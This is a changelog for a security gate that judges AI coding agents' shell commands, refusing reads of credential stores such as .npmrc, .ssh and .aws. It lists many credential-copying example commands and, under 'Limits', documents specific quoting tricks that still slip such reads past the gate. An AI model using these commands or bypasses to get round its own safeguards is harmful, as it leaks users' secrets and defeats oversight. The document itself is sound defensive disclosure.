  build && cd .. && cp -r .aws /tmp/out`. What is refused there is a store the line names; a
  whole folder taken there without naming a store is not, as below. A read after `&&` is
  judged only where the move goes when the move is plain and its folder is known from the
  line, meaning a literal relative folder, a drive-absolute folder (on Linux and macOS, an
  absolute one), `/c/...`, or `~` as the line's first command or after commands that each
  keep the home folder (`SECURITY.md` names them). Otherwise, and after `;` or in a
  may-not-run body, it is judged from the folder before as well.
- **So is one reached by a climb a loop repeats.** 0.23.0 read such a loop's moves once:
  from `~/proj/src` it let `for i in 1 2; do cd ..; cat .npmrc; done`, the same loop with
  `cp -r .ssh /tmp/out`, and PowerShell's `foreach ($i in 1,2) { cd ..; Get-Content .npmrc
  }` through, where the second pass reads the home folder's.
- **Another user's home folder reached by a climb is refused, where the line stands for
  certain.** 0.23.0 refused such a folder written in full and let it through when a line
  climbed to it: `Get-Content ..\..\..\bob\.npmrc`, `cd ..\..\..\bob; Get-Content .npmrc`,
  bash's `cat ../../../bob/.npmrc` and `cd ../../../bob && cat .npmrc`, a copy of the whole
  folder (`cp -r ../../../bob /tmp/out`), and the climb written out as moves (`cd ..; cd ..;
  cd ..; cp -r bob /tmp/out`), each from `~/a/b`. It let through a climb past the root (`cat
  /../home/bob/.npmrc`), a climb above the home folder written out (`cat
  ~/../../home/bob/.npmrc`), a climb on a line that moves somewhere else too (`cat
  ../../../bob/.npmrc; cd /tmp`, `(cd /tmp); cat ../../../bob/.npmrc`), one given to a
  program's own move (`git -C ../../../bob/.ssh status`, `make -C ../../../bob/.ssh`,
  `robocopy ..\..\..\bob D:\out /E`), one given to a variable
  (`NPM_CONFIG_USERCONFIG=../../bob/.npmrc npm whoami`, from `~/a`), and, with the gate in
  `/`, a relative path to another user's home folder (`cat home/bob/.npmrc`, `cp -r home/bob
  /tmp/x`). A `..` at a root now stays there, as the system reads it. A store named after a
  loop that repeats `cd ..` is refused too (`for i in 1 2 3 4; do cd ..; done; cat
  home/bob/.npmrc` from `~/a/b`). The exception: a line that gives a name an empty value
  written as nothing before the read (`LC_ALL= cat ../../bob/.npmrc`) still passes, as
  below. `SECURITY.md` says which moves are read, and how.
- **A line whose loop copies cannot all be made in time is refused as unread.** A line of
  loops is read as a copy for each item. Where the copies could not all be made inside the
  15 seconds a call's readings have, 0.23.0 went on with the line as written and judged it
  by that, so a loop over another user's files with `.npmrc` among its items could pass
  late. 0.23.1 refuses such a line. Shown by
  `test_a_loop_whose_copies_are_not_all_made_in_the_reading_time_is_refused`
  (`tests/test_deny_list_store_floor.py`).
- **One policy judged from several threads at once.** In 0.23.0 a call that carried several
  commands could lose both of its time bounds while another call was judged on the same
  policy object in another thread, and an ordinary call could be refused by an error (7 of
  2,284 calls with four threads on Python 3.9; none seen on 3.12). Each call now keeps what
  it works out for itself, and takes the folder the gate runs in once, as it begins. Shown
  with the bounds lowered for the test:
  `test_two_threads_that_share_a_policy_are_judged_as_each_alone` and
  `test_the_gate_judges_in_the_thread_it_runs_in` (`tests/test_deny_list_calls_at_once.py`).
  A program that changes its folder while a call is judged has names made whole from the
  first folder and the disk read from where it then stands.

### Changed

- **Two readers.** 0.23.0's reader is kept in the package, whole and unchanged, as
  `recusal/_credentials_0230.py`. A call the new reader passes is read by it too, and
  refused where it refuses. So the lines 0.23.0 refused without need are still refused: `cd
  ~/proj && cat .npmrc` from the home folder, `cd .. && cat .npmrc` from `/home`, and a
  loop's own word read as a path (`cd /home; for f in "$@"; do echo "$f"; done`). Where
  both refuse, the refusal's text is the new reader's.
- **A bound on the work, and on the time.** A line whose moves take more than 6,000,000
  steps to follow is refused (`too_much_work`), never read in part. The 30 seconds of
  reading and judging a call are checked between pieces of the work and once more as judging
  ends, where a call that has taken more than 30 seconds is refused (`too_slow_to_judge`),
  whatever was found, by the policy every gate builds and an application embeds
  (`deny_list_policy`), for every tool; 0.23.0 looked at that clock only between wildcard
  readings. The call can end later than 30 seconds: the stores are read in a line's
  written-out copies without a look at the clock.
- **A nested line is read once.** Nearly every copy of a line of loops holds the same
  nested lines (`"$(...)"`, `bash -c '...'`). The new reader keeps each answer while one
  line is read and gives it again where everything the reading asks is the same, counting
  its steps again. Of 120,587 calls judged with and without it (the 72,551 of the public
  lists and 48,036 real commands, the clocks off), none differs in what is found; the steps
  counted differ on 3 of the real commands, which count 21 to 44 more without it.
- **Two questions asked less often, with the same answers.** One pattern of the gate's own
  rules (a move or removal of a control folder) is asked only of text that holds a word it
  cannot match without (`.claude`, `.git`, `.codex`, `recusal`, `site-packages`,
  `dist-packages`, `conf.d`, `New-Item` or `ni`). And whether a command unpacks an archive
  is asked once for the command, where each of its words asked it before. Neither changes an
  answer: the 72,551 calls of the public lists and the 48,036 real commands, judged with the
  clocks off, are found the same with each change as without it. It is no general gain in
  speed: a slow line that names one of those words is as slow as before.

**Cost: what is refused now that 0.23.0 let through**

- **A climb that certainly arrives in the folder that holds the home folders counts as being
  there.** There, every word a command is given, other than an option or a URL, is read as a
  user's home folder, as 0.23.0 reads it after `cd /home`. 0.23.0 did not follow the
  relative spelling; 0.23.1 does: by moves (`cd ..; cd ..; npm test` from `~/proj`), in one
  move (`cd ../..; npm test`, `cd ../..; git status` and `cd ../..; cat README.md` from
  `~/proj`, `cd ..; npm test` from the home folder), by a called function (`up() { cd ..; };
  up; npm test` from the home folder) and in a path (`cat ../../README.md` from `~/proj`,
  `python ../x.py` from the home folder). A command given no word passes (`cd ../..; make`,
  `cd ../..; pytest`). Of 68 common commands run there, 49 are refused that 0.23.0 let
  through (`test_common_commands_in_the_folder_that_holds_the_home_folders`,
  `tests/test_deny_list_home_climb.py`). Running the command from the project avoids it.
- **A climbing path to another user's folder inside text given to a program is refused,**
  as 0.23.0 refused the same folder written from `~` there: `python -c
  "open('../../bob/.npmrc')"` from `~/a`.
- **A credential store named in text given to a program is refused where the moves before
  it, or in it, lead there.** From `~/proj`, `cd src && python -c "s = 'git -C ../../.ssh
  status'"` is refused, and so is a here-document given to `python -` that holds `cd
  ~/x/y; foreach ($i in 1..2) { Set-Location .. }; Get-Content .npmrc`; 0.23.0 let both
  through. The same lines on `../../notes` and `notes.txt` pass.
- **A move inside brackets is read as one that may have moved the line.** bash's `( )`
  keeps a move inside; PowerShell's and cmd's brackets move the session, and no syntax
  tells the gate which shell reads the line. So from a project directly under the home
  folder, `(cd .. && cat notes.txt); make > ../out.txt` is refused. Naming the path avoids
  it (`cat ../notes.txt`), and so does the program's own option (`git -C .. status`, `make
  -C ..`) or `pushd .. && cat notes.txt && popd && make > out.txt`.
- **How often a function or an alias that climbs is called is not counted.** A command
  after it is read from every folder above, and refused for a store it names there. From
  `~/proj/src`, `up() { cd ..; }; up; cat .npmrc` and `alias up='cd ..'; up; cat .npmrc`
  are refused, though the file there is the project's own; `cd ..; cat .npmrc` passes
  there. Ordinary work after such a climb passes: `while [ ! -d .git ]; do cd ..; done; cat
  README.md`.
- **A line that may stand in more than 64 folders is refused where it holds a path that
  climbs.** After `;`, each move that may not happen doubles them: from `~/proj`, `cd a; cd
  b; cd c; cd d; cd e; cd f; cd g; cat ../x` is refused, and passes without `cd g`. A line
  whose moves reach more than 64 folders that may lead to a store is refused for that store
  as in 0.23.0, with every other user's home folder counted as one. The folders that may
  lead to a store that the line is followed into are counted too, and past 64 of them the
  line is lost there: a relative read after them is refused as unread, and a store's whole
  path is refused for it. A line past that count that reads nothing passes, unless it also
  defines an alias that climbs: `alias up='cd ..'; cd d0; cd d1` and so on to `cd d29`, then
  `make`, is refused; without the alias it passes.
- **A line of PowerShell given to Claude Code's `Bash` tool is read as bash reads it too:**
  `cd src\app` moves into `srcapp`, one folder, so from `~/proj` `cd src\app; Get-Content
  ../../../todo.txt` is refused.
- **Judging takes longer where two readers read many copies.** The slowest of the real
  commands we hold, a test matrix of three loops with 193 copies, has its last copy made
  between 12.1 and 12.8 of the 15 seconds, depending on the hour, alone on an Intel Core
  i9-14900K under Windows 11; with four calls judged at once it is refused as unread (15.2
  seconds). The longest made line measured (250 copies of nested lines, at the caps) is
  judged in 23.8 seconds where 0.23.0 took 16.0 (on the tree before the last change, which
  did not touch this line), so a slower machine can refuse one that 0.23.0 let through. A
  shorter line, or the loop in a script file, avoids it.

**What passes that might be expected to be refused: ordinary work after a move that may not
have happened.** Where a line stands in a folder only because an earlier move may have
failed or been skipped, a folder's name may be empty, or a folder named when the line runs
may lie deeper than one level, 0.23.1 refuses a store the line names there and nothing
else. So these pass from `~/proj`, as in 0.23.0: `cd tools/gen; make; cd ../..; git add -A`,
the same with `make test` and `git commit -m "$msg"`, `cd src; make; cd ..; cp -r ../lib
vendor`, `cd src; make; cd ..; pip install -e ../lib`, `cd src; cat ../../notes.txt` and `cd
build; cmake ..`.

**Limits: what still passes, as in 0.23.0**

- **After a move that may not have happened, a whole folder taken without naming a store is
  not refused.** So these pass: another user's home folder taken whole (`cd build; cd
  ../..; cp -r bob /tmp/out` from `~/proj`, `cd zzz; cp -r ../../bob /tmp/out` from `~/x`);
  the folder above searched (`cd /work/app; grep -rl TODO ..` from `~/proj`); and your own
  home folder, or its `.config`, taken whole (`cd build; cd ../..; cp -r . /tmp/out` from
  `~/a/b`, `cd build; cd ..; cp -r .config /tmp/out` from `~/proj`). A store named there is
  refused (`cd zzz; cat ../../bob/.npmrc` from `~/x`, `cd build; cd ..; cp -r
  .config/gcloud /tmp/out` from `~/proj`), and where the move has happened the line is
  judged where it stands: `cd ../..; cp -r bob /tmp/out` from `~/proj` is refused.
- After a loop, or a called function, that climbs, a home folder copied whole by a bare
  name is not seen: from `~/proj`, `for i in $(seq 2); do cd ..; done; cp -r bob /tmp/out`;
  from `~/proj/src`, `up() { cd ..; }; up; up; up; cp -r bob /tmp/out`. Written out (`cd
  ..; cd ..; cp -r bob /tmp/out` from `~/proj`) it is refused.
- A loop whose own word is part of the path is followed once: from `~/proj/src`, `for d in
  x .; do cd ..; cat $d/.npmrc; done`.
- An unquoted name that is empty is the home folder to bash: `cd $d; cat .npmrc` from
  `/srv/app` passes, and may read the home folder's.
- A value whose first part is a wildcard is not read as a path from where the line stands:
  `x='.np*' sh -c 'cat $x'` from the home folder passes.
- A commit message whose quote is closed by an escape the gate does not read as one: the
  commands after it are taken for the message (`git commit -m "x \" -m "; cat ~/.npmrc;
  echo " y"`).
- A here-string fed to a shell is not read for the consent rule (`bash <<< 'recusal init
  --allow-cleanup yes'`).
- A loop inside a line held in a word is not followed where the loop's word builds the name
  of a one-file store in the home folder: `bash -c 'for f in npm x; do cat ~/.${f}rc;
  done'`. A store in a folder is refused there (`~/.$f/credentials`).
- PowerShell: a store's folder built by `Join-Path` and piped on is not read (`Join-Path
  $HOME .aws | Get-ChildItem | Get-Content`).
- **Three ways a line can still hide a store, as it could in 0.23.0.** The examples are
  lines we ran; each kind is wider than its examples.
  1. *A command in double quotes whose output a line gives to a name.* Written as a default,
     it is not read for any store we tried: `TOKEN="${TOKEN:-$(cat ~/.aws/credentials)}"`
     passes, and the same with `~/.ssh/id_rsa`, `~/.npmrc`, `~/.netrc`, by a relative path,
     and with another user's `.npmrc` and `.ssh/id_rsa`. In backticks most pass: ``a="`cat
     ~/.aws/credentials`"``, `.npmrc` and `.netrc` (``a="`cat ~/.ssh/id_rsa`"`` is refused).
     With `$( )`, of the stores' files only `.npmrc` passes, by a relative path or `$HOME`
     (`a="$(cat ../.npmrc)"`, `a="$(cat ../../bob/.npmrc)"`, `a="$(cat $HOME/.npmrc)"`);
     `a="$(cat ~/.aws/credentials)"` and `a="$(cat ../.netrc)"` are refused. A store's
     folder taken whole there passes, from `~` and by a relative path, and so does another
     user's home folder: `a="$(tar cz ~/.ssh | base64)"`, `a="$(tar cz ../.aws | base64)"`,
     `a="$(cp -r ../.ssh /tmp/o)"` and `a="$(tar cz ../../bob | base64)"` from `~/proj`. The
     same without the quotes (`a=$(cat ../.npmrc)`) and outside a value (`echo "$(cat
     ../.npmrc)"`) are refused.
  2. *An apostrophe after a command that only prints, lists or tests names.* After `echo`,
     `printf`, `ls`, `dir`, `tree`, `du`, `stat`, `find`, `test`, `[`, `[[` and the pattern
     of `grep` and `rg`, an escaped apostrophe hides the commands that follow it: `echo
     'don'\''t'; cat ~/.aws/credentials` passes, and so do `echo it\'s; ...` and `echo
     $'it\'s'; ...`. A comment that holds an apostrophe does the same after these
     commands but `grep` and `rg` (`ls # it's`, then the read on a new line), and so does a
     here-document in which a line begins with one of these commands and holds one (`cat
     <<EOF`, `echo it's`, `EOF`, then `cat ~/.npmrc`); plain text in a here-document hides
     nothing (`it's fine` there, and the read after it is refused). An apostrophe in
     double quotes hides nothing (`echo "it's"; cat ~/.npmrc` is refused), and after a
     command that reads its words as files the line is refused (`cat`, `python`, `git
     commit -m`, `npm test`, `make`, `docker run`, `rm`, `curl`, `sed`, `awk`).
  3. *A name given an empty value written as nothing.* `LC_ALL= cat ../.npmrc` passes, and
     so do `A=; cat ../.npmrc` and `export A=` followed by the read on a new line: a
     `.npmrc` named by a relative path after it is not seen. This reaches another user's
     too: `LC_ALL= cat ../../bob/.npmrc` passes from `~/a`, where the same read without the
     prefix is refused by this release. `LC_ALL='' cat ../.npmrc`, `LC_ALL=C cat
     ../.npmrc`, `env LC_ALL= cat ../.npmrc`, `LC_ALL= cat ~/.npmrc` and a store's folder
     (`LC_ALL= cp -r ../.ssh /tmp/out`) are refused.
  Each is pinned by a test that passes today, so the day one is closed the test says so.
- `SECURITY.md` lists the rest.

### Tested

- On this release's tree before this section was added, on an Intel Core i9-14900K under
  Windows 11, each run in 16 shares at once: the whole suite with Python 3.12 and the locked
  development requirements, twice (28,039 and 28,036 passed, 4,637 skipped), and once each
  with Python 3.10 (27,727 passed, 4,937 skipped) and Python 3.9 (27,687 passed, 4,988
  skipped). Each test that failed in those runs, under that load, passed alone, twice, on
  the Python it failed on.
- On Linux (Ubuntu 24.04 under WSL2, Python 3.12.3): the 15 test files this release adds or
  changes, and the fuzz harnesses' tests, twice: 8,642 passed, 158 skipped.
- The framework environments CI builds, each from its hash-locked requirements, Python 3.12
  on Windows: LangChain 675 passed, OpenAI Agents 1,914, OpenAI 808, Google ADK 522, CrewAI
  302, LlamaIndex 114, Pydantic AI 501, the MCP cookbook 57.
- `ruff check`, `ruff format --check`, and mypy 1.20.2 on the package (34 source files): no
  issues.
- 48,036 real commands of the sessions that built recusal, judged by this version and by
  0.23.0 with the clocks off, each from four folders: the folder it was written in, the home
  folder, a project under it, and a folder outside it. In all four, none that 0.23.0 refuses
  passes. Newly refused: 17 from the folder each command was written in, 105 from the home
  folder, 11 from a project under it, 14 from a folder outside it. The home folder's run is
  a made case and no measure of ordinary use: 97 of its 105 fall under "A climb that
  certainly arrives in the folder that holds the home folders counts as being there." Of the
  17, 9 fall under "A climbing path to another user's folder inside text given to a program
  is refused," 2 under "A climb that certainly arrives in the folder that holds the home
  folders counts as being there." and 2 under "A line that may stand in more than 64 folders
  is refused where it holds a path that climbs."; 4 under "A credential store named in text
  given to a program is refused where the moves before it, or in it, lead there." (the Codex
  CLI's auth file, an SSH folder, the npmrc twice). 48,034 are counted: two raise an error
  while they are judged, in both versions, and are not counted; the Claude Code gate refuses
  a call whose judging raises (`tests/test_claude_code_robust.py`,
  `test_hook_emits_deny_on_policy_error`). With the clocks off, this run says nothing of
  time.
- The 445 slowest of them, each judged alone, at rest, with the clocks on, two passes: in
  each, none that 0.23.0 passes is refused for time. One is refused for time in both
  versions (15.7 and 16.0 seconds; 16.9 on 0.23.0). Two that 0.23.0 passes are refused, each
  for the npmrc it names, as with the clocks off.
- The limit tests pin 93 lines that pass, with the 75 nearest that are refused
  (`tests/test_deny_list_text_limits.py`).
- Not run on that tree: macOS.

## [0.23.0] - 2026-12-14

A MINOR release of the kernel, in Beta. It adds a check that someone other than the operator
can run on an audit log: `recusal audit check LOG` reads the log once, against a checkpoint
you supply, and gives two results, never one: how far the history is verified, and, for a call,
what that verified part shows. A checkpoint is a `COUNT:HASH` you supply, or a C2SP checkpoint
(the signed-note form transparency logs use: the log's origin, its size and a Merkle root)
that the log signs with ML-DSA-44, with Ed25519 as an opt-in second line, and that a witness
you run cosigns. `recusal key generate` makes the keys, and a reference witness and a step
that delivers each checkpoint to it are in the package, for one process. Built and tested: 25
new test files with 900 tests; among them the operator's attempts against a witness you run
(26 tests), run again against a wheel that a test builds and installs, which a CI job of its
own runs on Linux, macOS and Windows with a skip counted as a failure; and a proof vector
anyone can check by hand (`examples/proof-vector`), which 13 tests run. The kernel still has
no runtime dependencies and supports Python 3.9: signing, and checking a signature, need
`pip install "recusal[witness]"` (`cryptography` 48.0.0 or later). **Existing projects:**
nothing to repair. What the gates refuse and let through does not change; `recusal init`
writes the cleanup grant as it writes its other files (below). The plugin's vendored copy is
regenerated. Each adapter stays on its own version.

New in 0.23, and in Beta: `recusal audit check` (its output, its JSON keys and its exit
codes), `recusal key generate`, and the reference witness and delivery modules
(`recusal.witness`, `recusal.deliver`, `recusal.tlog_witness`, `recusal.tlog_deliver`) are
outside the frozen list in [STABILITY.md](STABILITY.md#what-is-frozen) until a release says
otherwise.

### Added

- **`recusal audit check LOG`: a log checked against a checkpoint you supply.** Give it as
  `--checkpoint COUNT:HASH` (a count of entries and the last entry's hash) or
  `--checkpoint-file FILE` (a C2SP checkpoint, alone or as a signed note). The history is
  `VERIFIED` as far as the checkpoint covers, or `SHORT OF CHECKPOINT`, `CONFLICT`, `BROKEN`
  or `SIGNATURE FAILED`; entries after the checkpoint are named as unwitnessed, never
  verified, and a checkpoint of no entries beside a log that holds some says `NOTHING
  COVERED`. Beside it the command names what is known of who made the checkpoint:
  `as_given`, `not_checked`, `authenticated` (its log's signature verifies under a key you
  gave with `--key`), `witnessed` (that, and every witness you required with `--witness`
  cosigned it under the key you gave), `witness_missing` or `signature_failed`. Where a
  witness you required did not confirm the checkpoint, the first line leads with `NOT
  WITNESSED` or `SIGNATURE FAILED`, the history says `MATCHES CHECKPOINT`, never `VERIFIED`,
  and no call is allowed or refused. `--call HASH` reports one call as of the checkpoint.
  `--max-age` sets a freshness limit you choose (there is no default), dated by the
  cosignatures of the witnesses you required where you required one; past it, or with a
  signed time ahead of this computer's clock, the first line says `OVERDUE`, exit 2.
  `--origin` refuses a checkpoint of another deployment. `--json` writes the result with its
  `headline`, the bytes read (their SHA-256 and size) and the checkpoint's age; `--html FILE`
  writes one offline page from that result, with no script, image or link. Exit 0 verified,
  or `NOTHING COVERED` (it exits as a history that verified); 1 short, a conflict, broken or a
  signature failed; 2 not established (a signed checkpoint
  whose log signature was not checked, a witness missing, overdue), or nothing it can check
  (a `COUNT:HASH` that is not one, a key it cannot use); 3 a call provisional or not
  established. The reference is
  [docs/CLI.md](docs/CLI.md#audit-check).

  **Limits:**
  - **Exit 0 with `VERIFIED` does not mean a witness of yours saw the history.** Beside an
    `as_given` checkpoint (a `COUNT:HASH`, or a C2SP checkpoint with no signature) or an
    `authenticated` one (its log's signature verifies under a key you gave, and no witness
    was required), the history reads `VERIFIED` and the command exits 0. Only `witnessed`,
    with `--witness` and that witness's key, says a witness of yours cosigned it. Read the
    qualifier after the semicolon: `checkpoint as_given (checked against a checkpoint you
    supplied; it carries no signature, so nothing shows who made it)`, and for
    `authenticated`, `with no witness required (--witness), so nothing shows a witness of
    yours saw it`.
  - What the check cannot show: a record the operator never writes; records written, then
    held back from your witness and left out of the log handed over (a fresh cosignature
    shows your witness was asked recently, not that it was shown everything); an entry
    written false when it is appended, then delivered; a witness that colludes with the
    operator, or cosigns again from a state that holds nothing of the log; a witness key the
    operator gave you rather than one you obtained yourself; whether a newer checkpoint
    exists. [docs/CLI.md](docs/CLI.md#when-the-operator-is-the-one-you-check) gives each
    attempt with what the command shows.
  - The age is read from this computer's clock, with no allowance: a signed time ahead of it
    is `overdue` under a limit.
- **`recusal key generate NAME --out FILE`**: a new signing key in a new file, ML-DSA-44 by
  default, or Ed25519 for a log's opt-in second line, in the layout of Go's note package
  (`golang.org/x/mod/sumdb/note`), with its verifier key printed. A file that exists is never
  written over. On POSIX the file is owner-only (0600); on Windows it takes its folder's
  access list, which recusal neither sets nor checks, and the command says so.
- **The modules behind it.** `recusal.tlog`: a Merkle tree beside the hash chain, over the
  same entries, in the shape RFC 6962 and RFC 9162 give, with inclusion and consistency
  proofs, and the C2SP checkpoint and `add-checkpoint` texts. `recusal.checkpoint`:
  `check_log`, the one result the command prints, and `verify_through` and `disposition` for
  a `COUNT:HASH`. `recusal.tlog_witness`: `TreeWitness`, a reference C2SP witness that
  cosigns a tree head only where it extends the last one it cosigned, answers 400, 403, 404,
  409 or 422 as tlog-witness gives them, and keeps each refusal it makes after the origin and
  the log's signature check out. `recusal.tlog_deliver`:
  `deliver_checkpoint`, `deliver_and_record` and `keep_delivering`, which send a log's tree
  head and a consistency proof to a witness outside the append path, and resume from the
  witness's answer after a restart. `recusal.witness` and `recusal.deliver`: a witness that
  signs a chain checkpoint only for submitted entries that extend the history it accepted,
  and the step that submits them; it sees the entries' bodies. The witnesses and delivery
  are references for one process: two processes sharing a witness's store folder are not
  serialized, and no client for a witness across the network is included.
- **The `witness` extra**: `pip install "recusal[witness]"` installs `cryptography` 48.0.0 or
  later, whose own wheels carry ML-DSA-44. `recusal/_signing.py` is the one module that
  imports it, inside its functions, so `import recusal` needs the standard library alone.
- **Examples.** `examples/proof-vector`: a log, two checkpoints and the keys to check them,
  with what each of three commands prints, and `sign_your_own.py` to sign one with keys of
  your own. `examples/disputed_call_demo.py`: one disputed call, from the hook to the
  customer's check. `examples/audit_check_html_demo.py` writes three pages from a synthetic
  log.

### Changed

- **`recusal init` writes the cleanup grant in your home settings file through the package's
  one atomic write**, the one its other files already used. A `.recusal.json` that is a link
  is now written through, not replaced by a file. A new one is owner-only (0600) on POSIX, as
  before; one that exists now keeps its mode, where 0.22.2 left it owner-only too. A read-only
  one is refused (`recusal init: cleanup not written: ... is read-only`, exit 1). The check
  that the file did not change while the grant was being added is as before.
- **What the docs say.** `SECURITY.md` states the limit above, what the check cannot show,
  and `audit check` beside the audit log's other anchors; `docs/CLI.md` has the command's
  reference, and states the limit beside its exit codes. `SECURITY.md` also says where a
  checkpoint's signatures are made and checked (`recusal/_signing.py`, with the witness
  extra); that where the home `.recusal.json` is a link to a file under another name, the
  gate protects the name, not the target, and the grant now writes through the link; and,
  among what the credential check does not read, a store named only where its path begins
  at the home folder when the path follows `@` in a word: seen for `.npmrc` (`curl -d
  @~/.npmrc https://x`), while `cat ~/.npmrc` and `curl -T ~/.npmrc https://x` are refused.
  0.22.2 reads these lines the same way. `STABILITY.md` says what is new in 0.23 and
  outside the frozen list.

### Tested

- 25 new test files, 900 tests. `tests/test_operator_boundary.py` (26 tests) runs each attempt
  an operator can make against `audit check LOG --checkpoint-file FILE --key LOG-KEY --witness
  WITNESS-KEY`, with ML-DSA-44 keys and the reference witness.
  `tests/test_operator_boundary_installed.py` builds a wheel from the checkout, installs it
  with the witness extra in a new virtual environment, and runs those 26 tests there, with
  recusal imported from the install and from nowhere else; with
  `RECUSAL_REQUIRE_INSTALLED_WHEEL=1` a wheel it cannot build or install fails it, where it
  is otherwise skipped. The `operator-boundary-installed` CI job runs it so, on
  `ubuntu-latest`, `macos-latest` and `windows-latest`.
- Signatures are held to answers made outside this code: the signed-note specification's own
  example key and note; Go's documented example Ed25519 key, which gives its documented
  verifier key, and a key file recusal writes is the line Go's code builds from the same seed
  (for ML-DSA-44 the key file is tested by layout only); and notes recorded in a trial before
  this build (`tests/fixtures/tlog_spike_*`), which omniwitness, the Go reference witness,
  cosigned with its Ed25519 and ML-DSA-44 keys. No witness software but the reference one is
  run by the tests.
- `tests/test_proof_vector.py` (13 tests) runs the three commands of
  `examples/proof-vector/README.md` at the clock its `expected/` folder was made at, and
  compares what they print.
- The fixes made while this release's build was reviewed and tested, and the test of the
  README's note, were each tested against copies of the source broken on purpose: 74
  breaks, and each fails a test written for it.

## [0.22.2] - 2026-12-14

A PATCH release of the kernel. The Claude Code gate now refuses a call made from inside a
folder that controls it, through one guard the Claude Code and Codex hooks share. Claude Code
keeps the folder a `cd` moved its shell to: observed on Claude Code 2.1.346, after `cd
.claude` every later event's `cwd` is the project's `.claude`, so `echo x > settings.json`
there writes `.claude/settings.json` and names no protected path. 0.22.1 let it through, and
said so. The Codex gate now asks the same guard, and so lets through a read or a move alone
where it refused it before. **Existing projects:** nothing to repair. The gates `recusal init`
writes for Claude Code and Codex, and the plugin, call these hooks, so they use the guard once
the package is upgraded. The plugin's vendored copy is regenerated. Each adapter stays on its
own version.

### Fixed

- **The Claude Code gate refuses a call made from inside a folder that controls it.** The
  folders are those the Codex gate already read: `.claude`, `.codex` and `.git` anywhere on
  the resolved path (so `.claude/hooks` and `.git/hooks` too), `site-packages`,
  `dist-packages`, a folder named `recusal` that holds neither `.git` nor `pyproject.toml`
  (the package the gate imports; a folder named `recusal` with no `__init__.py` that keeps
  a project below it is not the package, so a project kept inside a folder named `recusal`,
  or a checkout at `.../recusal/recusal`, is a project, on both hosts, while a `.git` planted
  inside the package does not open it), the folder the running gate imported recusal from,
  whatever it holds, Codex's own folder
  (`CODEX_HOME`, or `~/.codex`) and the virtual environment running the gate. Inside one, only these get past the guard to the
  policy: a read-only tool (`Read`, `Grep`, `Glob`, `LS`, `NotebookRead`, `WebFetch`,
  `WebSearch`, `TodoWrite`, `Task`, `Agent`); a `Bash` line that is exactly one `cd`, `pwd`,
  `ls`, `cat`, `head`, `tail` or `grep`; and a `PowerShell` line that is exactly one `cd` or
  `Set-Location` with one literal path, written in printable ASCII only (PowerShell also
  reads the curly single quotes as a quote, so `cd 'a<U+2019>;Set-Content settings.json x
  #'` runs a second command; found by a review of the first build of this release, and
  refused). A `Bash` line is refused where it chains commands
  (`;`, `&&`, `||`, `|`, a new line), holds a `<` or a `>` anywhere (a redirection, a
  here-doc or here-string, a process substitution), a command substitution (`$(...)`, a
  backquote), a `$` not followed by a variable's name or a quote (`${...}`, `$((...))`), a
  parenthesis or a brace outside quotes, or an `&` outside quotes; and where its command word is not one of the seven
  names written plainly: `\cat`, `"cat"`, `command cat`, `builtin cd`, `X=1 cat`,
  `/bin/cat`, `$X` and `c?t` are refused. Its arguments may hold wildcards and variables:
  these commands only read. The line is read with the deny-list's own command reader and
  word splitter, and a line the two read differently is refused. Everything else is
  refused, and the agent leaves the folder with `cd ..`. The guard runs before the policy,
  in every posture, in the event's folder, or the process's where the event names none:
  the folder the settings judge the call in. A call it lets through is still judged by the
  policy: `cat .codex/auth.json` is refused by `credential_read`, as before. The finding is
  `claude_code_protected_cwd`. Codex records keep `codex_protected_cwd`, which they already
  carry, so each host's record names its own check.

  **Limits:**
  - Inside such a folder the Claude Code gate refuses every tool outside the read-only list:
    `Write` and `Edit` even with an absolute path to a file elsewhere, MCP tools, `Skill`,
    and the plan and question tools. The agent leaves with `cd ..` first.
  - The folders include any folder named `recusal` without `.git` or `pyproject.toml`,
    `site-packages`, `dist-packages` and the gate's virtual environment. Claude Code keeps
    the folder a `cd` moved its shell to, so after a `cd` into one of these the Claude Code
    gate now refuses there too.
  - A folder named `recusal` that holds no `__init__.py`, `.git` or `pyproject.toml` is
    not refused when a project's top folder (one holding `.git` or `pyproject.toml`) lies
    below it on the path. A package always holds `__init__.py`, removing it from the project
    folder is a refused write, and the package the running gate imported is refused by where
    it is, whatever it holds.
  - Claude Code's `PowerShell` tool was not observed with the guard, so inside a control
    folder it gets past the guard only with one `cd` or `Set-Location` to a literal path
    written in printable ASCII, so a path with a letter past ASCII is refused there.
  - The guard reads the line as written: an alias or a function the agent's shell defines
    under one of the seven names runs in its place.

  **Not read:** the Claude Code gate reads a credential store's name as the call writes it,
  not from the event's folder. Inside Codex's folder, `cat auth.json` gets past the guard and
  is not refused (`cat .codex/auth.json` is), nor is `cat .credentials.json` inside
  `~/.claude`. 0.22.1 let these through too. The Codex gate moves into the call's folder, and
  refuses `cat auth.json` there.

### Changed

- **The Codex gate lets through a read or a move alone inside a control folder.** This is a
  change of behaviour on a shipped hook. 0.22.1 refused every call but a read-only tool
  inside `.codex`, `.git` and the other control folders. With the shared guard, a `Bash` line
  that is exactly one `cd`, `pwd`, `ls`, `cat`, `head`, `tail` or `grep`, as above, now gets
  past the guard there and is judged by the policy. Every other call there is refused as
  before, with the same `codex_protected_cwd` finding and `decided_by: "gate:codex_protected_cwd"`
  on the record; the refusal's text now says what runs there. Refusing an interactive
  session stays the Codex gate's alone. `recusal.codex.protected_cwd` is still importable;
  it lives in the shared module now.
- **What the docs say.** `SECURITY.md` no longer says the Claude Code gate lets a bare write
  through from inside `.claude` or `.git`, and states the limits above; it and the README
  say what the Codex gate lets through inside a control folder.

### Tested

- The guard, through each host's hook function and through the gate `recusal init` writes
  for each host, run as the host runs it with a decoy home folder, from `.claude`, `.git` and
  `.git/hooks`: 7 lines pass (`cd ..`, `pwd`, `ls`, `ls -la`, `cat NOTE.txt`, `grep x
  NOTE.txt`, `head -n 3 NOTE.txt`) and 40 are refused by the guard, among them `echo x >
  settings.json`, `cp x settings.js?n`, `cat NOTE.txt | grep x`, `head -n 3 NOTE.txt; tail
  -n 3 NOTE.txt`, `git log`, `find . -fls out`, `X=1 cat NOTE.txt`, `cat NOTE.txt &` and
  `cat "$(rm settings.json)"`. From
  the project root the same `echo x > settings.json` is not refused by the guard.
  `cat .codex/auth.json` is refused by `credential_read` after the guard lets it through, on
  both hosts; on Codex so is `cat auth.json` from inside Codex's folder. On Claude Code, a
  relative `Write` of `settings.json` from `.claude` is refused, `Read` passes, and an event
  with no `cwd` is judged in the process's folder. Each new test was run against copies of
  the source with the guard broken: skipped on Claude Code, a redirection allowed, a pipe
  allowed, one more command name allowed (`echo`, `git`), an unknown program allowed, the
  `$` check dropped, and `.git` left out of the folders; each break fails tests.
